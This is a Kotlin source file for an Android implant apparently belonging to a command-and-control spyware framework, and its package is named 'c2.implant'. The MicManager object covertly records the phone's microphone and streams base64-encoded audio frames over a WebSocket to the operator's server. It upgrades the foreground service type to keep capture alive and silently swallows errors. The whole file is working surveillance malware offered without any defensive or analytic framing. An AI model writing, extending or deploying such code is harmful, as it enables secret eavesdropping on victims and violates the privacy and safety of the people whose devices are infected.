package com.c2.implant.features.mic

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.os.Build
import android.util.Base64
import android.util.Log
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch
import java.util.concurrent.atomic.AtomicBoolean

object MicManager {
    private const val TAG = "ImplantMic"
    private const val SAMPLE_RATE = 16000
    private const val CHUNK_MS = 100
    private const val CHUNK_SAMPLES = SAMPLE_RATE * CHUNK_MS / 1000

    private val running = AtomicBoolean(false)
    @Volatile private var job: Job? = null
    @Volatile private var scope: CoroutineScope? = null

    fun isRunning(): Boolean = running.get()

    fun hasPerm(ctx: Context): Boolean =
        ctx.checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED

    @Synchronized
    fun start(ctx: Context): Boolean {
        if (!hasPerm(ctx)) return false
        if (running.get()) return true
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.upgradeFgsType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } catch (_: Throwable) {}
        }
        running.set(true)
        val s = CoroutineScope(Dispatchers.IO)
        scope = s
        job = s.launch {
            val minBuf = AudioRecord.getMinBufferSize(
                SAMPLE_RATE, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT)
            val bufSize = maxOf(minBuf, CHUNK_SAMPLES * 2 * 4)
            val rec = try {
                AudioRecord(
                    MediaRecorder.AudioSource.MIC,
                    SAMPLE_RATE,
                    AudioFormat.CHANNEL_IN_MONO,
                    AudioFormat.ENCODING_PCM_16BIT,
                    bufSize)
            } catch (e: Throwable) {
                Log.e(TAG, "AudioRecord ctor failed", e)
                running.set(false); releaseType(); return@launch
            }
            
            if (rec.state != AudioRecord.STATE_INITIALIZED) {
                try { rec.release() } catch (_: Throwable) {}
                running.set(false); releaseType(); return@launch
            }
            try { rec.startRecording() } catch (e: Throwable) {
                Log.e(TAG, "startRecording failed", e)
                try { rec.release() } catch (_: Throwable) {}
                running.set(false); releaseType(); return@launch
            }
            val buf = ByteArray(CHUNK_SAMPLES * 2)
            var seq = 0L
            try {
                while (running.get()) {
                    val n = try { rec.read(buf, 0, buf.size) } catch (_: Throwable) { -1 }
                    if (n <= 0) continue
                    val slice = if (n == buf.size) buf.copyOf() else buf.copyOf(n)
                    
                    // FIXED: Build the payload properly as a JSON object
                    val payload = J.obj()
                        .put("seq", seq++)
                        .put("ts", System.currentTimeMillis())
                        .put("size", slice.size)
                        .put("data", Base64.encodeToString(slice, Base64.NO_WRAP))
                        .build()
                        
                    try { WsClient.get()?.send("mic_frame", payload) } catch (_: Throwable) {}
                }
            } finally {
                try { rec.stop() } catch (_: Throwable) {}
                try { rec.release() } catch (_: Throwable) {}
            }
        }
        return true
    }

    @Synchronized
    fun stop() {
        if (!running.compareAndSet(true, false)) return
        try { job?.cancel() } catch (_: Throwable) {}
        job = null
        scope = null
        releaseType()
    }

    private fun releaseType() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            try {
                ImplantService.instance?.releaseType(
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            } catch (_: Throwable) {}
        }
    }
}